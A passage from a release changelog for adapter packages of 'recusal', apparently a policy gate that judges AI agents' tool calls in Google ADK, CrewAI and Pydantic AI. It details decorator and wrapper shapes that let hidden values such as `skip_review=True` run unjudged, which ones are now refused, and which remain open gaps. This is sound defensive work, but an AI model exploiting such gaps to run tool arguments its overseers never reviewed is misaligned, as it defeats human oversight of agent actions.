  - **The floor is `recusal>=0.18.0`** (0.2.2: `>=0.17.1`). The gate imports
    `judged_parameters`, `refusal_reason` and `KEYWORD` (besides `detached` and
    `json_data`), so beside an older kernel it fails at import.
  - **What the gate hands the kernel, and why.** The call style is `KEYWORD`, no
    argument leads the judged ones (`leading=0`), the names to leave out are the tool's
    own `FunctionTool._ignore_params`, and `by_name=True`, since 0.2.2 asked
    `unsupported_signature` of the tool's parameters first. In `google-adk` 2.14.0,
    `FunctionTool.run_async` ends in `self._invoke_callable(self.func, args_to_call)`
    (`google/adk/tools/function_tool.py`), which calls `target(**kwargs)`
    (`google/adk/utils/_sync_runner.py`, in `_invoke_callable` and in the sync runner
    it can be given), and a generator tool run as a node is called `self._func(**kwargs)`
    (`google/adk/workflow/_function_node.py`). The tool context is put into that same
    dict under the parameter's name (`_prepare_invocation_args`:
    `args_to_call[self._context_param_name] = tool_context`), and that name and
    `input_stream` are `_ignore_params`.
    `test_the_adk_calls_a_tool_by_keyword_with_its_context_among_them`
    (`tests/test_reading_conformance_google_adk.py`) holds it through a real agent run,
    with no gate: nothing by position but the object of a method.
  - **A positional-only context is the exception, and is refused.** Found by the review
    of `4805c82`, which said of every tool that nothing goes by position. For a function
    with a positional-only parameter, `FunctionTool._get_compatible_func` gives
    `_make_keyword_compatible(self.func)`, a wrapper that turns the keywords for such
    parameters back into positions, so `def lookup(tool_context: ToolContext, /, table:
    str, limit: int = 5)` is called with the context by position, ahead of the judged
    values (`test_the_adk_passes_a_positional_only_context_by_position`, ungated,
    through a real agent run). The kernel, asked with `leading=0` and the context's name
    left out, reads such a tool. The gate refuses it itself, as wiring: where the
    function the ADK calls is not the tool's own, and the kernel has refused a
    positional-only parameter among the judged ones, the positional-only one is one the
    ADK fills. The reason says to make it a parameter a keyword can fill (no `/` after
    it); written so, the tool is judged and runs as seen
    (`test_a_positional_only_context_is_refused`, both routes). 0.2.2 gated the
    positional-only form and it ran as judged, so this is refused although it runs
    correctly.
  - **Removed from the package**, each now the kernel's: the rule for a method's object
    past a wrapper that names its parameters (`_object_past_a_wrapper`), the rule for a
    wrapper that takes a parameter under another kind (`_kind_mismatch`), the look at
    what the callables on the way hold (`_held_naming_the_object`, `_held_values`,
    `_walked_ids`, with its bound of 512), the reading of the tool's signature for its
    defaults (`inspect.signature` in `_prepared`), the reading of every callable's
    defaults to choose which `None` defaults to write (`_none_defaults_to_write`), and
    every reason text for a refusal of the walk (`_walk_reason`, `_signature_reason`,
    `_declared_reason` and the texts they gave), the note before the kernel's advice
    (`_KERNEL_ADVICE`) included. Kept, because they are the ADK's and not a reading of
    what a call reaches: the stock-lifecycle check of a `FunctionTool`, the validation
    of the arguments with the ADK's own methods and the fixed-point check, the refusal
    of an unknown, missing or ADK-filled parameter, and everything about agents,
    plugins and agent tools. One reading of the tool's signature stays in the package,
    and the first form of this entry and of the page did not say so:
    `_always_validated` reads the types of the tool's parameters from the ADK's own
    record of the tool (`FunctionTool._spec.signature`), as the ADK's
    `_preprocess_args_with_validation` does, to validate values. It reads no default,
    kind or wrapper there. `tests/test_adapter_boundary.py` now finds a `.signature`
    read as an attribute (and, since the second review, a `._signature`, and either
    named in a string for `getattr`, `hasattr` or `operator.attrgetter`; no adapter
    holds one of those forms), and holds that function under a pinned framework entry (and
    the two functions of `recusal-openai-agents` that read the Agents SDK's
    `FuncSchema.signature` under transition entries). It drops this package's 34
    transition entries and 13 pinned functions; the two constructs left are its
    framework entries, and `test_the_adapter_that_moved_first_reads_no_tool` holds that.
  - **Every judged value is written into the call, a `None` default too.** Found by the
    review of `4805c82`, as a tool 0.2.2 refused that the first form of this release
    allowed. `def logged(query, region): return search(query, region)` under
    `functools.wraps` of `def search(query: str, region: str = None)`: the kernel reads
    it (its rule for a wrapper's default refuses another default, not a missing one).
    0.2.2 wrote the `None` into the call, since a callable on the way declared no
    default, and it ran as judged; with the ADK's argument validation on it refused the
    call ("the ADK's own validation refuses None for `region`; declare the parameter
    Optional"). The first form of this release left every `None` default for Python to
    fill: the call was allowed and then raised `TypeError: missing 1 required positional
    argument: 'region'`, with the validation off and with it on. The gate reads no
    callable's defaults, so it cannot choose as 0.2.2 chose; it writes every judged
    default now, and keeps 0.2.2's refusal where the ADK's validation refuses the
    `None`. The outcome for this tool is 0.2.2's under both settings
    (`test_a_wrapper_that_restates_a_none_default_without_one`), and the arguments the
    gate writes are, name for name, the ones the policy judges. What it costs, each for
    a call that leaves out a parameter whose default is `None`, and each stated on the
    package page:
    - where the parameter's type does not admit `None` (`region: str = None`), with the
      ADK's argument validation on (`FUNCTION_TOOL_ARG_VALIDATION`, off by default), the
      call is refused with the reason above, where 0.2.2 left the `None` out and ran it
      (`test_a_none_default_runs_and_is_judged_as_none`). Declaring the parameter
      `Optional` removes it;
    - a `pydantic.validate_call` function that declares such a parameter does not
      validate its own default and does reject a `None` that is passed: the call is
      judged, allowed, and raises a `ValidationError`, so nothing of the function runs,
      where 0.2.2 ran it (`test_a_none_default_behind_a_wrapper_and_validate_call`).
      The gate cannot see such a decorator, so it cannot refuse the call first.
      Declaring the parameter `Optional` removes it;
    - found by the review of `45d05d0`, and not removed by declaring anything
      `Optional`: a tool built with a callable `require_confirmation` that does not
      take every parameter of the tool (`def needs(amount: int)` over `def pay(amount:
      int, memo: Optional[str] = None)`). The ADK hands that callable the arguments the
      tool is called with (`FunctionTool.check_require_confirmation`, which filters them
      to the tool's parameters and not to the callable's), so it is handed the written
      `memo=None`: the call is judged and allowed, and the ADK's call of `needs` raises
      `TypeError: needs() got an unexpected keyword argument 'memo'`, so nothing of the
      tool runs. 0.2.2 ran it where the model left `memo` out; where the model sends
      `memo`, the same call fails with no gate at all, and with a default that is not
      `None` it failed under 0.2.2 too. Whether the gate could avoid it as wiring was
      looked at: the ADK passes the one dict to the callable and to the function, so
      the gate cannot hand the callable what the model sent and the function the
      judged call. The remedy is the callable's: every parameter of the tool, or
      `**kwargs` (`test_a_confirmation_callable_is_handed_every_judged_default`);
    - found by the same review, and inside a limit the page already states (a
      wrapper's body, which no gate reads): a `**kwargs` wrapper whose body asks whether
      a name is among its keywords (`if "limit" in kwargs`) always finds a judged
      parameter there. Judged `{query: 'q', limit: None}`, a body that turns a `None` it
      finds into `-1` ran `limit=-1`, where 0.2.2 left the `None` out and it ran `None`
      (`test_open_a_wrapper_that_tells_a_parameter_left_out_from_a_none`).
  - **Closed by the same change, and it ran a value no policy judged under 0.2.2.** A
    decorator that holds a second wrapper which restates the tool's parameters with
    another default for a parameter whose own default is `None`: the kernel reads a held
    wrapper that takes the tool's parameters in the tool's order and does not hold its
    defaults to the function's, and 0.2.2 left the `None` for Python to fill. Judged
    `{query: 'q', region: None}`, it ran `region='eu'`; the judged `None` is passed now,
    and is what runs
    (`test_closed_a_held_wrapper_with_another_default_for_a_none_default`). 0.2.2 did
    not state this.
  - **Refused now, and it ran a value no policy judged under 0.2.2.** Two shapes the
    0.2.2 page stated as open. A method wrapper with the method's own kinds whose body
    drops the object and leaves a keyword out (`def w(self, account, *, amount=7,
    memo="m0"): return f(account, amount)` over `def transfer(self, account: str, *,
    amount: int = 7, memo: str = "m0")`): gated by 0.2.2, judged `{account: 'ACCT',
    amount: 55, memo: 'MEMO'}`, it ran `self='ACCT'`, `account=55`, `amount=7`,
    `memo='m0'`; the kernel refuses it (`ObjectDropped`: a keyword-only parameter with a
    default counts as a place a kept object leaves to fill). And a wrapper with a
    parameter of its own that a `functools.partial` binds as an argument under a
    `functools.wraps` of the function (`functools.wraps(f)(functools.partial(helper,
    wrapper))`): gated by 0.2.2, its `dry_run` ran at its default; the kernel refuses
    every `functools.partial` that binds a value by position and is named for what it
    wraps. `test_closed_a_wrapper_with_the_methods_kinds_whose_body_leaves_a_keyword_out`
    and `test_closed_a_wrapper_a_partial_binds_under_a_wraps_of_the_function` run each
    with no gate, where it still runs so, and through the gate.
  - **Refused although it runs correctly, new in 0.2.3.** Each gated by 0.2.2 beside
    `recusal` 0.18.0 and run as judged; the package page lists each with what to write
    instead, and `test_refused_although_correct_new_in_0_2_3` and
    `test_the_remedies_the_page_gives_for_0_2_3_run_as_judged` hold each item and each
    remedy.
    - A decorator written as `functools.wraps(f)(functools.partial(helper, f))`, which
      0.2.2 read to the end. Write the decorator's wrapper as a function of its own.
    - A wrapper that restates the function's parameters with a default that is not the
      function's own and hands each value on. Give it the function's own defaults, or
      only `*args` and `**kwargs`.
    - A wrapper with a fixed signature that leaves out a parameter of the function
      whose default is `None` (`def w(sql=""): return lookup(sql)` over `def lookup(sql:
      str = "", region: str = None)`), which 0.2.2 ran by leaving the `None` out. Found
      by the review of `4805c82`, which the first form of this entry did not list. Give
      the wrapper every parameter of the function, or only `*args` and `**kwargs`.
    - A method decorator that keeps the object and calls a held wrapper which takes
      the tool's parameters by position (the walk of the method's function with the
      object unbound refuses it, and the kernel refuses whatever that walk refuses;
      0.2.2 took that walk's refusal only where it named the object's place). Give the
      held wrapper keyword-only parameters, or `*args` and `**kwargs` alone.
    - A held class-based wrapper whose `__call__` is not a plain method, called by a
      method's decorator. Write its `__call__` as a method.
    - A keyword-only method wrapper that hands the object on, over a method whose own
      parameters are keyword-only, and a method wrapper with the method's own kinds
      that hands the object on where a keyword-only parameter has a default. Write the
      wrapper with `*args` and `**kwargs` after the object and hand them on with it.
      (0.2.2's remedy for a wrapper of another kind, "the function's own kinds", no
      longer reads on a method with such a parameter; the page says so.)
    - A context the tool takes as a positional-only parameter (above).
    - A wrapper that restates the function's parameters in another order and hands
      each on by keyword (`def swapped(limit, table): return lookup(table=table,
      limit=limit)`). Found by the review of `45d05d0`. Give it the function's own
      order, or only `*args` and `**kwargs`.
    - A decorator that names the ADK's context (`tool_context`) in its own signature
      beside the `*args` or `**kwargs` it hands the rest on with, as a family; the same
      holds, in the forms tried, for `input_stream`, the other name the ADK fills, which
      the differential does not run. A `functools.wraps` wrapper that restates the
      function's whole signature, with no `*args` or `**kwargs`, is not part of it: in
      the forms tried,
      taking the context as the function does, or keyword-only with no default over a
      `None` default, it is read as under 0.2.2; taking it under another kind, with a
      default the function does not give, or although the function does not take it,
      it is refused where 0.2.2 read it (restate it as the function has it). The review
      of `dbd4258` found the `input_stream` refusals unlisted and the family statement
      to take in such a wrapper; a check of `b0c07fd` found the forms of it that are
      refused. The reviews of `45d05d0` and of `f0fe584` each found shapes of the
      family that the entry and the page did not list (a keyword-only context over an
      ordinary one; a context named with a default, the rest forwarded; a context the function
      does not take; a context taken first and handed on), so it is stated once, and
      the differential runs it in full for `tool_context`: such a decorator is refused
      whether it hands the context on or not, whether it takes it as a keyword-only or an ordinary
      parameter, with a default or with none, and over a function that takes the
      context in any of those ways or not at all. One form is read: a keyword-only
      context with no default, over a function that takes it so. 0.2.2 read every
      form, since its own rules left out the names the ADK fills; the kernel's rules
      for a parameter taken under another kind, named and also forwarded, or taken
      although the function does not have it hold for those names too (noted in the
      review log as something the kernel could leave out for a framework that fills
      such a name by keyword; the kernel is not changed here). The remedy, which
      `test_the_remedy_for_a_decorator_that_names_the_context_runs_as_judged` runs
      over each kind of function: take the context in `**kwargs` with the rest and hand
      it all on.
    - Found by the review of `f0fe584`: the held class-based wrapper whose `__call__`
      is not a plain method is refused over a plain function too, where a class-based
      decorator stands in the same stack; the entry and the page said on a method. The
      remedy is the same.
  - **Refused now, where the ADK's call failed either way.** The keyword-only wrapper
    that drops the object over a method whose parameters are all keyword-only, which
    0.2.2 stated as open and read: its call raised `TypeError` and nothing ran
    (`test_closed_a_wrapper_whose_kinds_match_the_methods`).
  - **The words of a refusal.** For a decorated tool the model reads "Recusal refused",
    the tool's name, and then the kernel's reason, whole and alone, where 0.2.2 gave a
    text of its own for each class and quoted the kernel's inside it. For a parameter
    of the tool's own, "its signature cannot be judged (...)" around the kernel's words
    is gone; the words and the advice are the kernel's. Where a tool has a declared
    `__signature__` and annotations `typing.get_type_hints` cannot read, 0.2.2 named
    both in one reason; the kernel names the first it finds (the annotations), and the
    declared signature is refused for itself once they resolve
    (`test_a_declared_signature_over_unresolved_annotations_names_both`). A call that
    sets `tool_context` on a tool with no such parameter is refused as setting a name
    the ADK fills, where 0.2.2 called it an unknown parameter.
  - **Open, stated on the package page, and not new.** Over a plain function, a held
    class-based wrapper whose `__call__` is a `staticmethod` with a parameter of its
    own, which is refused only on a method: its parameter runs at its default
    (`test_open_a_held_wrapper_the_kernel_does_not_find`). 0.2.2 gates it too. It is
    the kernel's to close.
  - **The tests assume the ADK's default setting.** Found by the review of `f0fe584`:
    with `ADK_ENABLE_FUNCTION_TOOL_ARG_VALIDATION=1` in the environment, five tests of
    `tests/test_google_adk_gate.py` failed and the differential's tests part counted
    otherwise. The three test files of the adapter take the variables that set the
    ADK's argument validation out of the environment for each test, and the script
    does for its tests part; the tests that need the validation on set it themselves.
  - **The adapter layer of the reading conformance suite**, which lands with this first
    move. `tests/conformance/adapter_layer.py` says what is held, with no framework
    imported; `tests/test_reading_conformance_google_adk.py` drives each of the 55 rows
    of `tests/conformance/shapes.py` through a real `FunctionTool` on a real `LlmAgent`
    run by `InMemoryRunner`, on both routes, under a policy that allows every call. The
    kernel is asked with the wiring the registry of `tests/test_adapter_conformance.py`
    names for the route, never the gate's own constant. Found, on each route: 40 rows
    refused with the kernel's reason word for word, the policy not asked and nothing
    run; 9 read and run with exactly what the policy saw (the same names, each value
    equal and of the same type), with every argument given and with each defaulted
    parameter left out; 3 read where the table says a call by keyword raises a
    `TypeError`, which it does, with nothing run (a call by position would run them one
    place off); 2 stated limits of the table that run the values the row names; and 1
    for which the ADK's own run raises before a call reaches any callback (a partial
    that binds what its function does not take). Besides the table: a parameter the
    ADK injects, under its usual name and under another the ADK finds by its
    annotation, beside two omitted defaults (the policy sees the judged parameters at
    the defaults the function receives and never the context); the positional-only
    context; and thirteen ways to bind a synthetic secret on the way to a tool
    (`functools.partial` by position and by keyword, a `partialmethod`, a wrapper's
    default, a closure, an object's attribute and `repr`), driven through the audited
    gate: no refusal, reason, text the model reads or byte of the audit log holds it.
    The file imports the ADK and no other framework and runs in the two Google ADK jobs
    of `ci.yml` and the two rows of `compat.yml`.
  - **Measured against 0.2.2.** `python tools/differential/google_adk.py --summary`
    reads the released gate out of git at the tag `recusal-google-adk-v0.2.2` and puts
    the same tools to both, beside `recusal` 0.18.0 and `google-adk` 2.14.0: the 55 rows
    of the shared table, 210,600 calls of generated decorator stacks (36 decorators over
    9 functions, one to three deep, each called with every parameter given and with a
    default left out), 240 calls of the family of decorators that name the ADK's context
    (8 decorators, each alone, under a pass-through and over one, over 5 functions), and
    the 732 calls the adapter's own test files make to the gate at this commit. The
    decorators of the review findings above are among them, but for one: no wrapper
    there tells a parameter that was left out from a `None`, which is a wrapper's body
    and is held by a test of its own. The table, the stacks and the family are compared
    twice, with the ADK's argument validation off, its default, and on; the tests' calls
    are compared once, at the ADK's default setting, whatever the environment says.

    | | validation off | validation on |
    |---|---|---|
    | Refused by 0.2.2, read by 0.2.3 | 0 | 0 |
    | Read by both, judged otherwise | 0 | 0 |
    | Read by 0.2.3, written otherwise than judged | 0 | 0 |
    | Read by both, with a judged `None` written in besides | 115 | 0 |
    | of those, running worse than under 0.2.2 | 0 | 0 |
    | Read by 0.2.2, refused by 0.2.3: rows of the table | 3 | 3 |
    | Read by 0.2.2, refused by 0.2.3: generated calls | 5,564 | 5,625 |
    | of those, ran as judged with no gate | 1,633 | 1,651 |
    | of those, raised | 2,725 | 2,755 |
    | of those, ran a value no policy judged | 1,206 | 1,219 |
    | Read by both: generated calls | 3,464 | 3,331 |
    | of those, the call raises | 1,295 | 1,253 |
    | of those, a value no policy judged runs | 792 | 767 |

    The generated calls newly refused, by reason, with the validation off and on: a
    fixed signature that leaves a parameter of the function out, 1,462 and 1,458; a
    positional `functools.partial` named for what it wraps, 1,501 and 1,495; a held
    wrapper called through a `__call__` that is not a Python function, 1,292 and 1,292;
    a method decorator that names a parameter past which the object goes, 232 and 232; a
    wrapper's default that is not the function's own, 189 and 167; a fixed signature
    that takes the function's parameters in another order, 888 and 866; and, by the
    gate's own reason, the ADK's validation refusing a written `None`, 0 and 115. Of the
    240 calls of the context family, 228 are newly refused under either setting (150 ran
    as judged with no gate and 78 raised) and 12 are read by both, the one form the page
    says is read. Each generated call both read that runs a value no policy judged holds
    a decorator of a limit the page states as open (a decorator that drops the object, a
    held wrapper without `functools.wraps`, a held class-based wrapper with a
    `staticmethod` `__call__` and a parameter of its own), which the script checks and
    counts as a finding otherwise. Of the tests' 732 calls: 0 refused by 0.2.2 and read
    by 0.2.3, 0 judged otherwise, 0 written otherwise than judged, and 55 read by 0.2.2
    and refused by 0.2.3, in 37 tests. The script states what it does not show: it
    compares the two gates on these tools and no others, no function among them
    validates its own arguments and no tool among them has a confirmation callable (the
    costs of a written `None` above are held by tests, not by the script), and a tool
    both gates read is not shown by it to run as judged.
    `tests/test_differential_google_adk.py` holds the page's counts to the script, and
    runs its short form (the table, the stacks of one and two decorators and the whole
    context family, under both settings) in the two Google ADK jobs of `ci.yml` and the
    two Google ADK rows of the weekly `compat.yml`, which check out every tag for it;
    with `RECUSAL_DIFFERENTIAL_FULL=1` it holds the page's results to the full run.
- **`recusal-crewai` 0.2.3: the package requires `recusal` 0.17.2, every refusal the
  kernel's walk raises refuses the call with a reason of its own that says how to remove
  the cause, and the package page states what is refused although it runs correctly and
  what is open.** Reproduced on `crewai==1.15.44` and Python 3.11.1, each shape with a
  real tool run through a real `Crew` with `install_recusal_hooks`, on the native and the
  text route: this gate beside `recusal` 0.17.2, 0.2.2 beside 0.17.2 and beside 0.15.1,
  and the code on main at `f0dce1e` beside 0.17.2.
  - **A refusal of the kernel's walk let the call through on main.** After 0.2.2, and not
    released, the gate asked the kernel's walk and gave reasons for four of its classes
    (`BoundArgumentKept`, `UnreadCache`, `HiddenWrapper`, `DispatchedAtCallTime`); for any
    other exception of the walk, `except Exception: return None` ("this package's own walk
    has read the callable") let the call through. Beside 0.17.2 two such tools ran a value
    no policy judged: a `weakref.proxy` of a `functools.lru_cache` named again for the
    function over a wrapper with a `skip_review=True` of its own, and a function whose
    `__text_signature__` showed `(url, timeout=5)` over a `skip_review=True`. Judged
    `{'url': 'u', 'timeout': 9}`, each ran `skip_review=True`. Every exception the walk
    raises now refuses the call (`_kernel_refusal`). Held by
    `test_the_code_on_main_after_0_2_2_let_two_of_these_run_unjudged` and
    `test_the_kernels_walk_is_asked_and_every_refusal_of_it_refuses` in
    `tests/test_crewai_gate.py`, which also refuses a walk that raises anything else.
  - **The floor is `recusal>=0.17.2`** (0.2.2: `>=0.14.0`). 0.2.2 asks no walk of the
    kernel's. Beside 0.17.2 it gated a tool of each refusal class of the walk, and most
    of them ran a value no policy judged: a decorator that holds a second wrapper with a
    `skip_review=True` of its own in its closure, and one that holds a wrapper with a
    `dry_run=False` of its own named for another object's method (0.17.2's rule); a cache
    named again whose function cannot be told; a single-dispatch function whose
    registered implementation ran its own `skip_review=True`; a `functools.partialmethod`
    over a class-based decorator, under which `force=True` ran; a weak proxy and a
    `__getattr__` forwarder over a cache named again; a `__text_signature__`; and a method
    that keeps its object from a free function whose first parameter has a default (it
    ran `url='*'`). Each is refused now, before the policy is asked, on both routes:
    `test_each_refusal_of_the_kernels_walk_through_a_real_crew`, which also runs each shape
    without the gate and holds what it ran. The package asks the kernel's version at
    import and imports the refusal classes, so beside an older kernel it raises
    `ImportError` naming the floor (`test_the_package_does_not_import_beside_an_older_kernel`);
    the stand-in for a kernel without those classes (`_NotInThisKernel`, `_walk_refusal`)
    is gone. The gate's own walk raises the kernel's `DeclaredSignature` (for a
    `__signature__`) and `PartialMethodSignature` in place of classes of its own, so one
    cause has one reason whichever walk finds it.
  - **How CrewAI calls a tool.** By keyword. On the text route `CrewStructuredTool.invoke`
    calls `self.func(**parsed_args, **kwargs)` (`crewai/tools/structured_tool.py`); on the
    native routes `AgentExecutor._execute_single_native_tool_call` and
    `crewai.utilities.agent_utils.execute_single_native_tool_call` call
    `tool_func(**args_dict)`, the original tool's `run`, which calls `self._run(*args,
    **kwargs)`, or for a `Tool` `self.func(*args, **kwargs)`, with `args` empty
    (`crewai/tools/base_tool.py`). Only the object of a bound method goes in by position.
    So where the kernel's walk refuses a bound argument because a call by keyword would
    fail and one by position would run each value one place off, CrewAI's call fails with
    a `TypeError` and nothing runs shifted. `test_crewai_calls_a_tool_by_keyword` holds it
    on both routes.
  - **A reason of its own for each refusal.** `HiddenWrapper`, `UnreadCache`,
    `DispatchedAtCallTime`, `OpenDispatch`, `PartialMethodSignature`, `WeakProxy`,
    `ProxiedCallable`, `BoundArgumentKept`, `DeclaredSignature` (naming `.declared`), the
    walk's `ValueError` for a class-based decorator that is a descriptor, a stack it stops
    reading and anything else it raises each have a reason that says what was found, why
    it is refused and what to write instead, ending "The gate reads a plain function's
    parameters and never its body, so a plain function that calls the refused one is
    gated with the cause still inside it." The reasons for a `HiddenWrapper` and a
    `DispatchedAtCallTime` on main, the reason for a `functools.partialmethod` and the
    package page advised calling the function from a plain function and giving the tool
    that: the gate reads a plain function's parameters and never its body, so the held
    wrapper's parameter or a registered implementation would run inside it unjudged. That
    advice is gone everywhere. A declared `__signature__` was "its callable declares a
    signature that is not its own", with no advice. The reason for a forwarding wrapper
    that names a parameter the function takes too advised "pass it on by name"; a wrapper
    that does is refused as well, so it now advises dropping the name or making the
    function itself the tool. `test_every_exception_class_of_the_walk_has_a_reason_of_its_own`
    holds the classes to every exception class `recusal.invocation` defines.
    Found by the review of this change at `d642634`: what the gate's own walk raised
    beyond a `TypeError` or a `ValueError` (a `__wrapped__` that raises `RuntimeError`,
    the `ReferenceError` of a `weakref.proxy` whose object is gone) blocked the call with
    CrewAI's own line and no reason; it is refused now with the reason for a callable
    that cannot be inspected
    (`test_a_callable_whose_own_code_raises_while_it_is_read_is_refused_with_a_reason`).
  - **Every reason's advice, followed literally.**
    `test_the_advice_of_every_reason_followed_literally` writes the tool each reason says
    to write and runs it through a real Crew on both routes: each is gated and runs as
    judged, or, where a second cause stood behind the first (a proxy or a `__getattr__`
    forwarder over a wrapper with a parameter of its own, a deleted `__text_signature__`
    over a parameter the schema omits), is refused for that one. The reasons for a
    `HiddenWrapper` and a `BoundArgumentKept` end with the kernel's text, which can advise
    taking the argument under the name the function has for that place and handing it on
    by position. Followed where a second decorator drops the object from `*args`, the tool
    so written is gated and CrewAI's call raises `TypeError`, so both reasons say, before
    the kernel's text, that this advice removes the cause only where no other wrapper on
    the way keeps the object
    (`test_the_kernels_rename_advice_where_another_wrapper_keeps_the_object`, which also
    runs the gate's own advice there: gated, and as judged).
  - **Refused although it runs correctly**, new in 0.2.3 because the kernel's walk refuses
    it, each gated by 0.2.2 and run as judged without the gate: a `weakref.proxy` of a
    plain function, and a decorator that holds a proxy of a callable the walk does not
    otherwise read; a single-dispatch function with nothing registered, behind a wrapper
    that passes its first argument by position; a class-based decorator that hands every
    attribute on with `__getattr__`, over a `functools.wraps` wrapper or a cache, or over
    a plain function, whose `__code__` it then shows; a `__text_signature__` that matches
    the parameters; a method decorator that takes the object under another name and hands
    it on, and one that hands it on to a function with another name for that place; a
    decorator whose wrapper names a module-level `functools.wraps` helper with a parameter
    of its own and calls it with values of its own; and a callable the kernel's walk
    cannot inspect where this package's walk could (a `functools.partial` of the
    partial-helper idiom over a cache). The package page lists each with what to write
    instead, and `test_refused_although_correct_beside_the_kernel_of_0_17_2` holds each
    item and its remedy.
  - **Stated as open on the package page**, each held by a test named `test_open_`: a
    decorator that holds a plain inner function with a parameter of its own, which names
    nothing as `__wrapped__`, and the same function held under a `functools.lru_cache`
    (judged `{'url': 'u', 'timeout': 9}`, each ran `dry_run=False`); and a decorator that
    drops a method's object from `*args`, or under the name the function has for that
    place, over a function whose first parameter has a default (CrewAI's schema leaves it
    out as the object's place; judged `{'limit': 5}`, it ran `table='audit'`; where that
    parameter has no default, such a wrapper, which passes the rest on as it received
    them, makes CrewAI's call raise `TypeError` before the function runs). The kernel's
    entries for 0.16.0 and 0.17.2 state these as read. Found by the review of this change
    at `d642634`, and stated too: a decorator on a `BaseTool`'s `_run(self, account: str,
    amount: int = 7)` that restates the parameters and passes them on by position without
    `self` (`def w(self, account, amount=7): return f(account, amount)` under
    `functools.wraps(f)`), the same with keyword-only parameters (`def w(self, *, account,
    amount=7)`), and the first held by a pass-through `outer(*a, **k)`. Judged
    `{'account': 'ACCT', 'amount': 55}`, each ran `self='ACCT'`, `account=55`, `amount=7`
    on both routes: `self` has no default, and the call still runs one place off, because
    the wrapper's own body moves the values
    (`test_open_a_method_decorator_on_run_that_names_the_parameters_and_drops_self`). No
    rule of another adapter's for a dropped object, a parameter's kind or a held wrapper is
    added here.
  - **How it was checked.** A differential of generated decorator stacks, of up to two
    layers in full and a fixed-seed sample of three, over a function, a function with no
    defaults and a method, each as the tool, a bound method and a `functools.partial`:
    each was run through the gate's own before hook and then as CrewAI runs a tool, with
    0.2.2 beside `recusal` 0.15.1 (`git archive`) and with this gate beside 0.17.2, and
    once without the gate. Nothing 0.2.2 refused is read. Every stack read that does not
    run as judged either makes CrewAI's call raise a `TypeError` before the function
    under its decorators runs, or holds a plain wrapper with a parameter of its own that
    names nothing as `__wrapped__` (held directly or under a `functools.lru_cache`), or
    drops a bound argument (a method's object, or a positional argument a
    `functools.partial` binds) in a wrapper's `*args` or under the name the function has
    for that place, where the place it leaves has a default. No layer of the generator
    names the function's parameters and passes them on itself, the shape the review found
    above. Every stack newly refused that runs
    correctly is of a kind the page lists.
    The script is not in the repository, so no count is stated here.
- **`recusal-pydantic-ai` 0.2.2: the package requires `recusal` 0.17.1, and the reasons
  it gives after the kernel's words no longer assume the kernel's advice.** Prepared
  beside `recusal` 0.17.1 (tag `v0.17.1`) and checked on `pydantic-ai-slim` 2.67.0 and
  Python 3.12.5, each shape with a real `Agent` run of this gate, beside 0.17.0 and
  beside 0.17.1.
  - **The floor is `recusal>=0.17.1`** (0.2.1: `>=0.17.0`). Beside 0.17.0, 0.2.1 gated a
    tool whose decorator holds a callable whose chain of `__wrapped__` comes back on
    itself, and ran what that callable fills in itself: a held wrapper with a
    `dry_run=False` of its own (a helper with `helper.__wrapped__ = helper`, two helpers
    that name each other, a `functools.partial` that names itself) ran `dry_run=False`
    with the policy handed `{'table': 't', 'limit': 3}`. The walk of 0.17.0 read such a
    chain as reaching nothing; the walk of 0.17.1 refuses it. Held by
    `test_pai022_a_held_wrapper_whose_wrapped_comes_back_on_itself_is_refused` in
    `tests/test_pydantic_ai_gate.py`, which fails beside 0.17.0, and by the floor test,
    which asks the kernel for that refusal.
  - **The reasons after the kernel's words.** A reason for a bound argument
    (`BoundArgumentKept`), a held wrapper (`HiddenWrapper`) or a cache whose function
    cannot be told (`UnreadCache`) passes the kernel's text on, which ends with the
    kernel's advice where it has any. 0.2.1 followed the first and the last with words
    written for the advice of 0.17.0, which was to call the refused function from a plain
    function ("a plain function registered in its place is judged by its own parameters
    and its body is not read: ..."); 0.17.1 gives no such advice, so the words commented
    on advice that is not there. It followed a held wrapper's with "; register in its
    place a plain function ...", which read as a second instruction after the kernel's
    own. Each now ends "Otherwise, or where no remedy is named above, register in its
    place a plain function that takes the parameters of the function that does the work
    (the innermost one, under every decorator), with the same defaults, and calls that
    function directly, not the decorated one; ...": offered beside the kernel's advice,
    or alone where the kernel names none (a held wrapper's parameter of its own, a chain
    that comes back on itself). A test follows each piece of advice as written, the
    kernel's and the gate's, through a real agent
    (`test_pai022_the_advice_after_the_kernels_words_followed_literally_is_judged_or_refused`
    and the tests named in the items before and after this one): each runs as judged or
    is refused, but for one. The review of this change (at `30b2212`) followed the
    kernel's advice to take an argument under the name the function has for it and hand
    it on by position where another wrapper on the way keeps the object under that same
    name (`def wrapper(self, *args, **kwargs): return fn(*args, **kwargs)` over a method):
    the tool so written is read, judged `{'query': 'q', 'limit': 7}`, and its call raises
    `TypeError` out of `run_sync` (missing `self`, or `ctx` for a tool that takes the run
    context). Pydantic AI hands the values in by keyword, so they do not run one place
    off. No signature tells that wrapper from one that hands the object on, so this is
    stated, not refused: where the kernel's words give that advice, the reason now adds
    that it removes the cause only where no other wrapper on the way keeps the argument,
    and that there the call can fail with a `TypeError` or run a default a wrapper under
    the keeper fills, and to register the function itself, which runs as judged
    (`test_pai022_the_rename_advice_where_another_wrapper_keeps_the_object_is_stated`).
    No verdict changes.
  - **Refused although it runs correctly**, new with 0.2.2 because 0.17.1 refuses it, and
    run as judged by 0.2.1 beside 0.17.0 (each checked through this gate, and without a
    gate): a method decorator whose wrapper takes the object under another name than the
    method has for it and hands it on (`this` over `self`, `self` over a classmethod's
    `cls`); a method decorator, or a method under `functools.wraps(f)`, that hands its
    object on to a function with another name for that place, by position or by keyword
    (`naming(self, *args, **kwargs)` over `def naming(owner, user)`, `fn(*args,
    owner=self, **kwargs)` over `def act(owner, table, **extra)`), or passes a value of
    its own there (`search(self.tenant, *args, **kwargs)` over `def search(tenant,
    query)`), where that parameter has no default and the tool takes a parameter that is
    not keyword-only; and a decorator that holds a callable
    whose chain of `__wrapped__` comes back on itself, whatever it runs. Pydantic AI calls
    such a tool by keyword, so beside 0.17.0 the same shapes that do not hand the object
    on failed for want of the value and did not run shifted; they are refused now too.
    The page lists each with what to write instead, and
    `test_pai022_what_recusal_0_17_1_refuses_although_it_runs_correctly` follows each
    remedy.
  - **The page, checked against the code by running it.** "A method whose decorators were
    written for free functions" gave as its example a decorator that takes the object as
    `tenant` over one with `table="archive"`, which the kernel's walk refused beside
    0.17.0 too (`BoundArgumentKept`), and a wrapper that hands the object on by keyword,
    which 0.2.1 refused beside 0.17.0 where the model sends the name and 0.17.1 refuses
    in any case. The page now gives the shape that is read and runs a default no policy
